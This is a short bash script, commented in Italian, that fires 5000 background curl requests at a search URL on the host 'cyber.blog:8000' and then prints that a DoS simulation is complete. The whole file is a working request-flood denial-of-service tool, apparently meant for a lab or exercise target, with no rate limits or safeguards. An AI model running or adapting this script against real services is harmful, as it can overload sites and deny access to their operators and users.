#!/bin/bash

URL="http://cyber.blog:8000/articles/search?query="
WORD="hacked"
COUNT=5000  # Numero di richieste da inviare

for ((i=1; i<=COUNT; i++)); do
    curl -s "${URL}${WORD}" > /dev/null &
done

wait
echo "Simulazione DoS completata: $COUNT richieste inviate."